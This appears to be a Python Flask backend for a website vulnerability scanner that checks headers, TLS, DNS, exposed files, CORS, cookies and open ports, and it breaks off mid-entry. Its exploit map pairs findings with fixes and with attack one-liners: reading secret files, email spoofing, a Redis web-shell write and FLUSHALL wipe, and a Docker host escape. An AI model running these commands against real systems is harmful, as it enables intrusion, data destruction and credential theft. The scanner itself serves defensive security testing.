#!/usr/bin/env python3
# scanner_backend.py
# Vulnerability scanner backend — Python 3.10+, Flask + asyncio
# Runs alongside the HTML frontend via /api/scan endpoint
# pip install flask flask-cors requests dnspython beautifulsoup4 cryptography

from flask import Flask, request, jsonify, Response, send_from_directory
from flask_cors import CORS
import requests, socket, ssl, json, re, time, threading, queue
import urllib.parse, hashlib, base64
from datetime import datetime, timezone
from bs4 import BeautifulSoup
from cryptography import x509
from cryptography.hazmat.backends import default_backend
import dns.resolver, dns.exception
import concurrent.futures

import os

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
app = Flask(__name__, static_folder=BASE_DIR, template_folder=BASE_DIR)
CORS(app)

# Read-only NVD CVE intelligence page and API.
from cve_lookup import cve_bp
app.register_blueprint(cve_bp)


UA = "Mozilla/5.0 (compatible; VulnScanner/1.0; +https://github.com/scanner)"
TIMEOUT = 8

# ─────────────────────────────────────────────────────────────────────────────
# CHECK MODULES
# Each returns: { id, name, severity, status, detail, evidence }
# severity: CRITICAL | HIGH | MEDIUM | LOW | INFO
# ─────────────────────────────────────────────────────────────────────────────

def check_headers(url: str) -> list:
    findings = []
    try:
        r = requests.get(url, timeout=TIMEOUT, headers={"User-Agent": UA},
                         allow_redirects=True, verify=False)
        h = {k.lower(): v for k, v in r.headers.items()}

        security_headers = {
            "strict-transport-security": {
                "severity": "HIGH",
                "name": "Missing HSTS",
                "detail": "HTTP Strict Transport Security not set. Browsers won't enforce HTTPS.",
                "check": lambda v: "max-age" in v.lower()
            },
            "content-security-policy": {
                "severity": "HIGH",
                "name": "Missing Content-Security-Policy",
                "detail": "No CSP header. XSS attacks have no browser-level mitigation.",
                "check": lambda v: len(v) > 0
            },
            "x-frame-options": {
                "severity": "MEDIUM",
                "name": "Missing X-Frame-Options",
                "detail": "Page may be embeddable in iframes — clickjacking risk.",
                "check": lambda v: v.upper() in ["DENY", "SAMEORIGIN"]
            },
            "x-content-type-options": {
                "severity": "MEDIUM",
                "name": "Missing X-Content-Type-Options",
                "detail": "MIME sniffing not disabled. Browsers may misinterpret content.",
                "check": lambda v: v.lower() == "nosniff"
            },
            "referrer-policy": {
                "severity": "LOW",
                "name": "Missing Referrer-Policy",
                "detail": "Full URL leaked in Referer header to third parties.",
                "check": lambda v: len(v) > 0
            },
            "permissions-policy": {
                "severity": "LOW",
                "name": "Missing Permissions-Policy",
                "detail": "Browser features (camera, mic, geolocation) not restricted.",
                "check": lambda v: len(v) > 0
            },
        }

        for header, cfg in security_headers.items():
            val = h.get(header, "")
            if not val or not cfg["check"](val):
                findings.append({
                    "id": f"HDR-{header.upper().replace('-','_')}",
                    "name": cfg["name"],
                    "severity": cfg["severity"],
                    "status": "VULNERABLE",
                    "detail": cfg["detail"],
                    "evidence": f"{header}: {val or '(absent)'}"
                })
            else:
                findings.append({
                    "id": f"HDR-{header.upper().replace('-','_')}",
                    "name": cfg["name"] + " — OK",
                    "severity": "INFO",
                    "status": "PASS",
                    "detail": f"Header present and correctly configured.",
                    "evidence": f"{header}: {val}"
                })

        # Server banner
        server = h.get("server", "")
        if server:
            findings.append({
                "id": "HDR-SERVER_BANNER",
                "name": "Server Version Disclosure",
                "severity": "INFO",
                "status": "INFO",
                "detail": "Server header discloses implementation details; informational hardening observation.",
                "evidence": f"Server: {server}"
            })

        # X-Powered-By
        powered = h.get("x-powered-by", "")
        if powered:
            findings.append({
                "id": "HDR-X_POWERED_BY",
                "name": "Technology Disclosure (X-Powered-By)",
                "severity": "INFO",
                "status": "INFO",
                "detail": "X-Powered-By discloses implementation details; informational hardening observation.",
                "evidence": f"X-Powered-By: {powered}"
            })

    except Exception as e:
        findings.append({"id": "HDR-ERROR", "name": "Header Check Error", "severity": "INFO",
                         "status": "ERROR", "detail": str(e), "evidence": ""})
    return findings


def check_ssl(host: str) -> list:
    findings = []
    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((host, 443), timeout=TIMEOUT) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as ssock:
                cert_der = ssock.getpeercert(binary_form=True)
                cert = x509.load_der_x509_certificate(cert_der, default_backend())
                proto = ssock.version()
                cipher = ssock.cipher()

                # Expiry
                now = datetime.now(timezone.utc)
                expires = cert.not_valid_after_utc
                days_left = (expires - now).days
                if days_left < 0:
                    findings.append({"id": "SSL-EXPIRED", "name": "SSL Certificate Expired",
                        "severity": "CRITICAL", "status": "VULNERABLE",
                        "detail": f"Certificate expired {abs(days_left)} days ago.",
                        "evidence": f"Expires: {expires.strftime('%Y-%m-%d')}"})
                elif days_left < 30:
                    findings.append({"id": "SSL-EXPIRING", "name": "SSL Certificate Expiring Soon",
                        "severity": "HIGH", "status": "VULNERABLE",
                        "detail": f"Certificate expires in {days_left} days.",
                        "evidence": f"Expires: {expires.strftime('%Y-%m-%d')}"})
                else:
                    findings.append({"id": "SSL-EXPIRY", "name": "SSL Certificate Valid",
                        "severity": "INFO", "status": "PASS",
                        "detail": f"Certificate valid for {days_left} more days.",
                        "evidence": f"Expires: {expires.strftime('%Y-%m-%d')}"})

                # Protocol version
                if proto in ["TLSv1", "TLSv1.1", "SSLv3", "SSLv2"]:
                    findings.append({"id": "SSL-WEAK_PROTO", "name": f"Weak TLS Protocol ({proto})",
                        "severity": "HIGH", "status": "VULNERABLE",
                        "detail": "Outdated TLS version in use — vulnerable to POODLE/BEAST.",
                        "evidence": f"Protocol: {proto}"})
                else:
                    findings.append({"id": "SSL-PROTO", "name": f"TLS Protocol — OK ({proto})",
                        "severity": "INFO", "status": "PASS",
                        "detail": "Modern TLS version in use.",
                        "evidence": f"Protocol: {proto}"})

                # Cipher strength
                if cipher and cipher[2] and cipher[2] < 128:
                    findings.append({"id": "SSL-WEAK_CIPHER", "name": "Weak Cipher Suite",
                        "severity": "HIGH", "status": "VULNERABLE",
                        "detail": f"Cipher key length {cipher[2]} bits is insufficient.",
                        "evidence": f"Cipher: {cipher[0]}, bits: {cipher[2]}"})

                # Key size from cert
                try:
                    pub_key = cert.public_key()
                    key_size = pub_key.key_size
                    if pub_key.__class__.__name__ == 'RSAPublicKey' and key_size < 2048:
                        findings.append({"id": "SSL-WEAK_KEY", "name": "Weak Certificate Key",
                            "severity": "HIGH", "status": "VULNERABLE",
                            "detail": f"RSA key size {key_size} bits is below recommended 2048.",
                            "evidence": f"Key size: {key_size} bits"})
                except:
                    pass

    except ssl.SSLCertVerificationError as e:
        findings.append({"id": "SSL-INVALID_CERT", "name": "SSL Certificate Invalid",
            "severity": "CRITICAL", "status": "VULNERABLE",
            "detail": "Certificate validation failed — possible MITM or misconfiguration.",
            "evidence": str(e)})
    except ConnectionRefusedError:
        findings.append({"id": "SSL-NO_HTTPS", "name": "HTTPS Not Available",
            "severity": "HIGH", "status": "VULNERABLE",
            "detail": "Port 443 refused — site may not support HTTPS.",
            "evidence": f"Connection refused on {host}:443"})
    except Exception as e:
        findings.append({"id": "SSL-ERROR", "name": "SSL Check Error",
            "severity": "INFO", "status": "ERROR", "detail": str(e), "evidence": ""})
    return findings


def check_dns(host: str) -> list:
    findings = []
    try:
        # SPF
        try:
            answers = dns.resolver.resolve(host, "TXT", lifetime=5)
            spf_found = any("v=spf1" in str(r).lower() for r in answers)
            if not spf_found:
                findings.append({"id": "DNS-NO_SPF", "name": "Missing SPF Record",
                    "severity": "MEDIUM", "status": "VULNERABLE",
                    "detail": "No SPF record — domain can be spoofed in email From headers.",
                    "evidence": f"TXT query for {host}: no v=spf1 record"})
            else:
                findings.append({"id": "DNS-SPF", "name": "SPF Record Present",
                    "severity": "INFO", "status": "PASS",
                    "detail": "SPF record found.", "evidence": ""})
        except (dns.exception.DNSException, dns.resolver.NoAnswer, dns.resolver.NXDOMAIN):
            findings.append({"id": "DNS-NO_SPF", "name": "Missing SPF Record",
                "severity": "MEDIUM", "status": "VULNERABLE",
                "detail": "Could not retrieve TXT records.", "evidence": ""})

        # DMARC
        try:
            dmarc = dns.resolver.resolve(f"_dmarc.{host}", "TXT", lifetime=5)
            dmarc_found = any("v=dmarc1" in str(r).lower() for r in dmarc)
            if not dmarc_found:
                findings.append({"id": "DNS-NO_DMARC", "name": "Missing DMARC Record",
                    "severity": "MEDIUM", "status": "VULNERABLE",
                    "detail": "No DMARC policy — phishing emails from this domain go unchecked.",
                    "evidence": f"_dmarc.{host}: no v=DMARC1 record"})
            else:
                findings.append({"id": "DNS-DMARC", "name": "DMARC Record Present",
                    "severity": "INFO", "status": "PASS", "detail": "DMARC policy found.", "evidence": ""})
        except:
            findings.append({"id": "DNS-NO_DMARC", "name": "Missing DMARC Record",
                "severity": "MEDIUM", "status": "VULNERABLE",
                "detail": "DMARC record not found.", "evidence": f"_dmarc.{host}"})

        # Zone transfer attempt
        try:
            ns_records = dns.resolver.resolve(host, "NS", lifetime=5)
            for ns in ns_records:
                try:
                    zone = dns.zone.from_xfr(dns.query.xfr(str(ns), host, timeout=3))
                    if zone:
                        findings.append({"id": "DNS-ZONE_TRANSFER", "name": "DNS Zone Transfer Allowed",
                            "severity": "CRITICAL", "status": "VULNERABLE",
                            "detail": "Nameserver allows AXFR — full DNS record dump possible.",
                            "evidence": f"NS {ns} responded to AXFR"})
                        break
                except:
                    pass
            else:
                findings.append({"id": "DNS-ZONE_TRANSFER", "name": "DNS Zone Transfer Blocked",
                    "severity": "INFO", "status": "PASS", "detail": "AXFR refused by all nameservers.", "evidence": ""})
        except:
            pass

    except Exception as e:
        findings.append({"id": "DNS-ERROR", "name": "DNS Check Error",
            "severity": "INFO", "status": "ERROR", "detail": str(e), "evidence": ""})
    return findings


def check_common_paths(base_url: str) -> list:
    """Require content signatures; a generic HTTP 200 is not evidence of exposure."""
    findings = []
    paths = [
        ('/.env', 'Environment File Exposed', 'CRITICAL'), ('/.git/HEAD', 'Git Repository Exposed', 'CRITICAL'),
        ('/.git/config', 'Git Config Exposed', 'CRITICAL'), ('/.htaccess', '.htaccess Exposed', 'HIGH'),
        ('/backup.sql', 'SQL Backup Exposed', 'CRITICAL'), ('/db.sql', 'Database Dump Exposed', 'CRITICAL'),
        ('/server-status', 'Apache Server Status', 'HIGH'), ('/server-info', 'Apache Server Info', 'HIGH'),
        ('/actuator', 'Spring Actuator Exposed', 'HIGH'), ('/actuator/env', 'Spring Actuator Env', 'CRITICAL'),
        ('/debug', 'Debug Endpoint', 'HIGH'), ('/metrics', 'Metrics Endpoint', 'MEDIUM'),
        ('/robots.txt', 'Robots.txt', 'INFO'), ('/sitemap.xml', 'Sitemap', 'INFO'),
        ('/.well-known/security.txt', 'Security.txt', 'INFO'),
    ]
    def verified(path, body):
        low = body.lower()
        if path == '/.env': return bool(re.search(r'(?m)^[A-Z][A-Z0-9_]*\s*=\s*\S+', body))
        if path == '/.git/HEAD': return bool(re.search(r'(?m)^ref:\s+refs/', body))
        if path == '/.git/config': return '[core]' in low and 'repositoryformatversion' in low
        if path == '/.htaccess': return bool(re.search(r'(?im)^\s*(rewriteengine|rewriterule|require all|deny from)\b', body))
        if path in ('/backup.sql', '/db.sql'): return bool(re.search(r'(?im)^\s*(CREATE TABLE|INSERT INTO|-- MySQL dump)', body))
        if path == '/server-status': return 'apache server status' in low and 'server uptime' in low
        if path == '/server-info': return 'server information' in low and 'apache' in low
        if path == '/actuator': return '"_links"' in body and 'health' in low
        if path == '/actuator/env': return 'propertysources' in low
        if path == '/debug': return any(x in low for x in ('debug toolbar','debug mode','stack trace','traceback (most recent call'))
        if path == '/metrics': return bool(re.search(r'(?m)^[a-zA-Z_:][a-zA-Z0-9_:]*\s+[-+0-9]', body))
        if path == '/robots.txt': return 'user-agent:' in low
        if path == '/sitemap.xml': return '<urlset' in low or '<sitemapindex' in low
        if path == '/.well-known/security.txt': return 'contact:' in low or 'expires:' in low
        return False
    def check(entry):
        path, name, severity = entry
        try:
            target = urllib.parse.urljoin(base_url.rstrip('/') + '/', path.lstrip('/'))
            r = requests.get(target, timeout=5, headers={'User-Agent': UA}, allow_redirects=False, verify=False)
            if r.status_code not in (200,206): return None
            body = r.text[:50000]
            if not verified(path, body): return None
            info = severity == 'INFO'
            return {'id':'PATH-'+path.strip('/').replace('/','_').replace('.','').upper(), 'name':name,
                    'severity':'INFO' if info else severity, 'status':'INFO' if info else 'VULNERABLE',
                    'detail':'Verified resource signature at '+path+' (HTTP '+str(r.status_code)+').',
                    'evidence':body[:200].replace('\n',' ').strip()}
        except Exception: return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        for result in ex.map(check, paths):
            if result: findings.append(result)
    return findings

def check_redirects(url: str) -> list:
    findings = []
    try:
        # HTTP → HTTPS redirect
        parsed = urllib.parse.urlparse(url)
        if parsed.scheme == "https":
            http_url = url.replace("https://", "http://", 1)
            try:
                r = requests.get(http_url, timeout=TIMEOUT, headers={"User-Agent": UA},
                                 allow_redirects=False, verify=False)
                if r.status_code in [301, 302, 307, 308]:
                    loc = r.headers.get("location", "")
                    if loc.startswith("https://"):
                        findings.append({"id": "REDIR-HTTP_HTTPS", "name": "HTTP→HTTPS Redirect — OK",
                            "severity": "INFO", "status": "PASS",
                            "detail": "HTTP correctly redirects to HTTPS.", "evidence": f"Location: {loc}"})
                    else:
                        findings.append({"id": "REDIR-HTTP_HTTPS", "name": "HTTP→HTTPS Redirect Misconfigured",
                            "severity": "MEDIUM", "status": "VULNERABLE",
                            "detail": "HTTP does not redirect to HTTPS.", "evidence": f"Status: {r.status_code}, Location: {loc}"})
                else:
                    findings.append({"id": "REDIR-NO_HTTPS", "name": "HTTP Not Redirected to HTTPS",
                        "severity": "HIGH", "status": "VULNERABLE",
                        "detail": f"HTTP endpoint returns {r.status_code} without redirecting to HTTPS.",
                        "evidence": f"HTTP {r.status_code}"})
            except:
                pass

        # Open redirect test
        test_url = url.rstrip("/") + "/?redirect=https://evil.example.com"
        try:
            r = requests.get(test_url, timeout=TIMEOUT, headers={"User-Agent": UA},
                             allow_redirects=False, verify=False)
            loc = r.headers.get("location", "")
            if "evil.example.com" in loc:
                findings.append({"id": "REDIR-OPEN_REDIRECT", "name": "Open Redirect Detected",
                    "severity": "MEDIUM", "status": "VULNERABLE",
                    "detail": "Redirect parameter not validated — phishing vector.",
                    "evidence": f"Location: {loc}"})
        except:
            pass

    except Exception as e:
        findings.append({"id": "REDIR-ERROR", "name": "Redirect Check Error",
            "severity": "INFO", "status": "ERROR", "detail": str(e), "evidence": ""})
    return findings


def check_cookies(url: str) -> list:
    findings = []
    try:
        r = requests.get(url, timeout=TIMEOUT, headers={"User-Agent": UA}, allow_redirects=True, verify=False)
        for cookie in r.cookies:
            issues = []
            if not cookie.secure: issues.append("Secure flag missing")
            if not cookie.has_nonstandard_attr("HttpOnly"): issues.append("HttpOnly flag missing")
            samesite = cookie.get_nonstandard_attr("SameSite", "")
            if not samesite: issues.append("SameSite not set")
            if issues:
                sensitive = bool(re.search(r"(session|sess|auth|token|jwt|login|sid)", cookie.name, re.I))
                findings.append({"id": "COOKIE-" + cookie.name.upper()[:20],
                    "name": ("Insecure Session Cookie: " if sensitive else "Cookie Hardening Note: ") + cookie.name,
                    "severity": "MEDIUM" if sensitive else "INFO",
                    "status": "VULNERABLE" if sensitive else "INFO",
                    "detail": "Cookie flags missing: " + ", ".join(issues) + ("" if sensitive else ". This alone does not prove a vulnerability for a non-authentication identifier."),
                    "evidence": "Set-Cookie: " + cookie.name + "=... " + "; ".join(issues)})
            else:
                findings.append({"id": "COOKIE-" + cookie.name.upper()[:20] + "_OK", "name": "Cookie Secure: " + cookie.name,
                    "severity": "INFO", "status": "PASS", "detail": "Cookie has Secure, HttpOnly and SameSite flags.",
                    "evidence": cookie.name + ": Secure, HttpOnly, SameSite=" + str(samesite)})
    except Exception:
        pass
    return findings

def check_forms(url: str) -> list:
    findings = []
    try:
        r = requests.get(url, timeout=TIMEOUT, headers={"User-Agent": UA},
                         allow_redirects=True, verify=False)
        soup = BeautifulSoup(r.text, "html.parser")
        forms = soup.find_all("form")
        for i, form in enumerate(forms[:10]):
            action = form.get("action", "")
            method = form.get("method", "get").upper()
            inputs = form.find_all("input")

            # CSRF token check
            has_csrf = any(
                inp.get("name", "").lower() in ["csrf_token", "_token", "authenticity_token",
                                                 "csrfmiddlewaretoken", "_csrf", "csrf"]
                or "csrf" in (inp.get("name", "") + inp.get("id", "")).lower()
                for inp in inputs
            )
            if method == "POST" and not has_csrf:
                findings.append({
                    "id": f"FORM-CSRF_{i}",
                    "name": f"Possible Missing CSRF Protection (Form #{i+1})",
                    "severity": "HIGH",
                    "status": "VULNERABLE",
                    "detail": f"POST form at '{action}' has no visible CSRF token field.",
                    "evidence": f"Form action={action}, method={method}, inputs={[inp.get('name','') for inp in inputs]}"
                })

            # Password in GET
            if method == "GET":
                for inp in inputs:
                    if inp.get("type", "").lower() == "password":
                        findings.append({
                            "id": f"FORM-PWD_GET_{i}",
                            "name": "Password Submitted via GET",
                            "severity": "CRITICAL",
                            "status": "VULNERABLE",
                            "detail": "Password field in a GET form — credentials exposed in URL and logs.",
                            "evidence": f"Form action={action}"
                        })

            # Autocomplete on password
            for inp in inputs:
                if inp.get("type", "").lower() == "password":
                    if inp.get("autocomplete", "").lower() != "off":
                        findings.append({
                            "id": f"FORM-AUTOCOMPLETE_{i}",
                            "name": "Password Autocomplete Enabled",
                            "severity": "LOW",
                            "status": "VULNERABLE",
                            "detail": "Browser may save password without user awareness.",
                            "evidence": f"input[type=password] missing autocomplete=off"
                        })
    except Exception as e:
        pass
    return findings


def check_cors(url: str) -> list:
    findings = []
    try:
        r = requests.options(url, timeout=TIMEOUT, verify=False,
                             headers={"User-Agent": UA, "Origin": "https://evil.example.com",
                                      "Access-Control-Request-Method": "GET"})
        acao = r.headers.get("access-control-allow-origin", "")
        acac = r.headers.get("access-control-allow-credentials", "")

        if acao == "*":
            findings.append({"id": "CORS-WILDCARD", "name": "CORS Wildcard Origin",
                "severity": "MEDIUM", "status": "VULNERABLE",
                "detail": "Any origin allowed — cross-site requests unrestricted.",
                "evidence": f"Access-Control-Allow-Origin: *"})
        elif "evil.example.com" in acao:
            sev = "CRITICAL" if acac.lower() == "true" else "HIGH"
            findings.append({"id": "CORS-REFLECT_WITH_CREDS", "name": "CORS Origin Reflected with Credentials",
                "severity": sev, "status": "VULNERABLE",
                "detail": "Server reflects arbitrary Origin and allows credentials — authenticated CORS attack possible.",
                "evidence": f"ACAO: {acao}, ACAC: {acac}"})
        elif acao:
            findings.append({"id": "CORS-PRESENT", "name": "CORS Header Present",
                "severity": "INFO", "status": "PASS",
                "detail": f"CORS configured for specific origin: {acao}", "evidence": f"ACAO: {acao}"})
    except Exception as e:
        pass
    return findings


def check_port_common(host: str) -> list:
    findings = []
    risky_ports = [
        (21, "FTP", "HIGH"), (22, "SSH", "LOW"), (23, "Telnet", "CRITICAL"),
        (25, "SMTP", "MEDIUM"), (53, "DNS", "LOW"), (80, "HTTP", "INFO"),
        (443, "HTTPS", "INFO"), (3306, "MySQL", "CRITICAL"), (5432, "PostgreSQL", "CRITICAL"),
        (6379, "Redis", "CRITICAL"), (27017, "MongoDB", "CRITICAL"), (8080, "HTTP-Alt", "INFO"),
        (8443, "HTTPS-Alt", "INFO"), (9200, "Elasticsearch", "CRITICAL"), (5984, "CouchDB", "HIGH"),
        (11211, "Memcached", "HIGH"), (2375, "Docker API", "CRITICAL"), (4243, "Docker API", "CRITICAL"),
    ]

    def try_port(entry):
        port, name, severity = entry
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            result = sock.connect_ex((host, port))
            sock.close()
            if result == 0:
                return port, name, severity, True
        except:
            pass
        return port, name, severity, False

    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
        results = list(ex.map(try_port, risky_ports))

    open_ports = [(p, n, s) for p, n, s, open_ in results if open_]
    closed_critical = [(p, n, s) for p, n, s, open_ in results if not open_ and s == "CRITICAL"]

    for port, name, severity in open_ports:
        is_expected = port in [80, 443]
        findings.append({
            "id": f"PORT-{port}",
            "name": f"Open Port: {port}/{name}",
            "severity": "INFO" if is_expected else severity,
            "status": "PASS" if is_expected else "INFO",
            "detail": f"Port {port} ({name}) is reachable; an open port alone does not establish a vulnerability.",
            "evidence": f"{host}:{port} → open"
        })

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# SCAN ORCHESTRATOR
# ─────────────────────────────────────────────────────────────────────────────

# ─────────────────────────────────────────────────────────────────────────────
# EXPLOIT TOOL + FIX METADATA
# ─────────────────────────────────────────────────────────────────────────────

EXPLOIT_MAP = {
    "HDR-STRICT_TRANSPORT_SECURITY": {
        "tools": [{"name": "sslstrip", "cmd": "sslstrip -l 8080  # MITM HTTP downgrade attack"}],
        "fix": "Add to your server config:<pre>Strict-Transport-Security: max-age=31536000; includeSubDomains; preload</pre>"
    },
    "HDR-CONTENT_SECURITY_POLICY": {
        "tools": [{"name": "Burp Suite", "cmd": "Burp Repeater → inject &lt;script&gt;alert(1)&lt;/script&gt; into reflected params"},
                  {"name": "XSStrike", "cmd": "python xsstrike.py -u 'https://target.com/?q=FUZZ'"}],
        "fix": "Add a strict CSP header:<pre>Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none';</pre>"
    },
    "HDR-X_FRAME_OPTIONS": {
        "tools": [{"name": "Clickjack PoC", "cmd": "&lt;iframe src='https://target.com'&gt;&lt;/iframe&gt;  # embed in attacker page"}],
        "fix": "Add header:<pre>X-Frame-Options: DENY\n# or for CSP: frame-ancestors 'none'</pre>"
    },
    "HDR-X_CONTENT_TYPE_OPTIONS": {
        "tools": [{"name": "Burp Suite", "cmd": "Upload HTML as image/jpeg — browser may execute if nosniff absent"}],
        "fix": "Add header:<pre>X-Content-Type-Options: nosniff</pre>"
    },
    "HDR-SERVER_BANNER": {
        "tools": [{"name": "searchsploit", "cmd": "searchsploit apache 2.4.49  # match banner version to known CVEs"},
                  {"name": "Shodan", "cmd": "shodan search 'Apache/2.4.49'"}],
        "fix": "In Apache: <code>ServerTokens Prod</code> / <code>ServerSignature Off</code>. In Nginx: <code>server_tokens off;</code>"
    },
    "HDR-X_POWERED_BY": {
        "tools": [{"name": "searchsploit", "cmd": "searchsploit php 7.4  # version fingerprinting"}],
        "fix": "In PHP: <code>expose_php = Off</code> in php.ini. In Express: <code>app.disable('x-powered-by')</code>"
    },
    "SSL-EXPIRED": {
        "tools": [{"name": "sslstrip / MITM", "cmd": "Any MITM tool will succeed — expired cert breaks chain of trust"}],
        "fix": "Renew certificate immediately. Use Let's Encrypt with auto-renewal:<pre>certbot renew --dry-run</pre>"
    },
    "SSL-WEAK_PROTO": {
        "tools": [{"name": "testssl.sh", "cmd": "testssl.sh --protocols https://target.com"},
                  {"name": "POODLE/BEAST", "cmd": "openssl s_client -ssl3 -connect target.com:443"}],
        "fix": "Disable TLS 1.0/1.1 in your server config:<pre># Nginx\nssl_protocols TLSv1.2 TLSv1.3;\n# Apache\nSSLProtocol -all +TLSv1.2 +TLSv1.3</pre>"
    },
    "SSL-INVALID_CERT": {
        "tools": [{"name": "mitmproxy", "cmd": "mitmproxy --mode transparent  # intercept traffic with invalid cert"},
                  {"name": "Burp Suite", "cmd": "Set browser to trust Burp CA — MITM possible"}],
        "fix": "Replace certificate with one signed by a trusted CA. Use Let's Encrypt (free):<pre>certbot --nginx -d yourdomain.com</pre>"
    },
    "DNS-NO_SPF": {
        "tools": [{"name": "swaks", "cmd": "swaks --to victim@example.com --from ceo@target.com --server mail.relay.com"},
                  {"name": "GoPhish", "cmd": "GoPhish phishing framework — spoof sender domain freely"}],
        "fix": "Add TXT record to your DNS:<pre>v=spf1 include:_spf.google.com ~all</pre>"
    },
    "DNS-NO_DMARC": {
        "tools": [{"name": "swaks", "cmd": "swaks --from admin@target.com  # spoofed email, no DMARC to block it"}],
        "fix": "Add DMARC record:<pre>_dmarc.yourdomain.com TXT \"v=DMARC1; p=reject; rua=mailto:dmarc@yourdomain.com\"</pre>"
    },
    "DNS-ZONE_TRANSFER": {
        "tools": [{"name": "dig", "cmd": "dig AXFR @ns1.target.com target.com  # dumps all DNS records"}],
        "fix": "In BIND: restrict zone transfers:<pre>allow-transfer { none; };</pre>In Windows DNS: disable zone transfer in zone properties."
    },
    "PATH-ENV": {
        "tools": [{"name": "curl", "cmd": "curl https://target.com/.env  # read DB passwords, API keys, secrets"}],
        "fix": "Move .env outside web root or block in nginx:<pre>location ~ /\\.env { deny all; return 404; }</pre>"
    },
    "PATH-GITHEAD": {
        "tools": [{"name": "git-dumper", "cmd": "git-dumper https://target.com/.git/ ./dumped-repo  # reconstruct full source"}],
        "fix": "Block .git in nginx:<pre>location ~ /\\.git { deny all; return 404; }</pre>"
    },
    "PATH-PHPINFOPHP": {
        "tools": [{"name": "curl", "cmd": "curl https://target.com/phpinfo.php  # reveals PHP config, paths, env vars"}],
        "fix": "Delete phpinfo.php from production. Never deploy it outside local dev."
    },
    "PATH-WPCONFIG": {
        "tools": [{"name": "curl", "cmd": "curl https://target.com/wp-config.php  # exposes DB credentials"}],
        "fix": "Move wp-config.php one directory above web root, or block it in .htaccess:<pre>&lt;Files wp-config.php&gt;\norder allow,deny\ndeny from all\n&lt;/Files&gt;</pre>"
    },
    "PATH-ACTUATORENV": {
        "tools": [{"name": "curl", "cmd": "curl https://target.com/actuator/env | jq  # dumps all env vars including secrets"}],
        "fix": "In application.properties:<pre>management.endpoints.web.exposure.include=health,info\nmanagement.endpoint.env.enabled=false</pre>"
    },
    "CORS-WILDCARD": {
        "tools": [{"name": "curl", "cmd": "curl -H 'Origin: https://evil.com' https://target.com/api/data  # CORS bypass"}],
        "fix": "Restrict CORS to specific origins:<pre>Access-Control-Allow-Origin: https://yourtrustedapp.com</pre>"
    },
    "CORS-REFLECT_WITH_CREDS": {
        "tools": [{"name": "Burp Suite", "cmd": "Burp Repeater → set Origin: https://attacker.com + Credentials: include → steal auth data"},
                  {"name": "CORS PoC", "cmd": "fetch('https://target.com/api', {credentials:'include'}) from attacker origin"}],
        "fix": "Never reflect arbitrary Origin with credentials:<pre>Access-Control-Allow-Origin: https://specific-origin.com\nAccess-Control-Allow-Credentials: true\n# Never: ACAO: * with ACAC: true</pre>"
    },
    "FORM-CSRF": {
        "tools": [{"name": "Burp CSRF PoC", "cmd": "Burp Suite → Engagement Tools → Generate CSRF PoC"},
                  {"name": "OWASP ZAP", "cmd": "Active Scan → CSRF detector → auto-generate attack page"}],
        "fix": "Add CSRF token to every POST form:<pre># Django: {% csrf_token %}\n# Flask: flask-wtf CSRFProtect(app)\n# Express: csurf middleware</pre>"
    },
    "FORM-PWD_GET": {
        "tools": [{"name": "Server logs", "cmd": "grep 'password=' /var/log/nginx/access.log  # passwords in plaintext logs"}],
        "fix": "Change form method to POST:<pre>&lt;form method=\"POST\" action=\"/login\"&gt;</pre>"
    },
    "REDIR-OPEN_REDIRECT": {
        "tools": [{"name": "Phishing URL", "cmd": "https://target.com/?redirect=https://evil.com  # trusted domain, malicious destination"},
                  {"name": "Burp Suite", "cmd": "Burp Scanner → passive scan → open redirect detection"}],
        "fix": "Whitelist allowed redirect destinations or use relative paths only:<pre># Python Flask example\nif not redirect_url.startswith('/'):\n    redirect_url = '/'\nreturn redirect(redirect_url)</pre>"
    },
    "COOKIE-": {
        "tools": [{"name": "Wireshark", "cmd": "wireshark -i eth0 -k  # capture cookie over HTTP if Secure missing"},
                  {"name": "XSS steal", "cmd": "document.cookie  # accessible via JS if HttpOnly missing"}],
        "fix": "Set all cookie flags:<pre>Set-Cookie: session=abc; Secure; HttpOnly; SameSite=Strict; Path=/</pre>"
    },
    "PORT-3306": {
        "tools": [{"name": "mysql", "cmd": "mysql -h target.com -u root -p  # direct DB access"},
                  {"name": "sqlmap", "cmd": "sqlmap -d mysql://root:@target.com/db --dbs"}],
        "fix": "Bind MySQL to localhost only:<pre># /etc/mysql/mysql.conf.d/mysqld.cnf\nbind-address = 127.0.0.1</pre>"
    },
    "PORT-6379": {
        "tools": [{"name": "redis-cli", "cmd": "redis-cli -h target.com FLUSHALL  # wipe entire cache unauthenticated"},
                  {"name": "redis-cli", "cmd": "redis-cli -h target.com CONFIG SET dir /var/www/html && CONFIG SET dbfilename shell.php && SET x '&lt;?php system($_GET[cmd]); ?&gt;' && BGSAVE"}],
        "fix": "Bind Redis to localhost and require auth:<pre>bind 127.0.0.1\nrequirepass YourStrongPassword</pre>"
    },
    "PORT-27017": {
        "tools": [{"name": "mongo", "cmd": "mongo target.com:27017  # unauthenticated access to all collections"},
                  {"name": "nosqlmap", "cmd": "nosqlmap --attack 1 --victims target.com"}],
        "fix": "Enable MongoDB auth:<pre># mongod.conf\nsecurity:\n  authorization: enabled\n# Then create admin user and restrict bind_ip</pre>"
    },
    "PORT-9200": {
        "tools": [{"name": "curl", "cmd": "curl http://target.com:9200/_cat/indices  # list all indexes"},
                  {"name": "curl", "cmd": "curl http://target.com:9200/_all/_search?q=*  # dump all data"}],
        "fix": "Enable Elasticsearch security:<pre>xpack.security.enabled: true\n# And firewall port 9200 from public internet</pre>"
    },
    "PORT-2375": {
        "tools": [{"name": "docker", "cmd": "docker -H tcp://target.com:2375 run -it -v /:/host alpine chroot /host  # full host escape"}],
        "fix": "Never expose Docker API without TLS auth. Remove -H tcp:// from dockerd or use:<pre>dockerd --tlsverify --tlscacert=ca.pem --tlscert=server.pem --tlskey=server-key.pem</pre>"
    },
    "PORT-23": {
        "tools": [{"name": "telnet", "cmd": "telnet target.com 23  # cleartext auth sniffable by MITM"},
                  {"name": "Wireshark", "cmd": "wireshark — capture and read telnet credentials"}],
        "fix": "Disable telnet completely. Use SSH:<pre>systemctl stop telnet.socket && systemctl disable telnet.socket</pre>"
    },
    # Payment-specific
    "PAY-NO_HTTPS": {
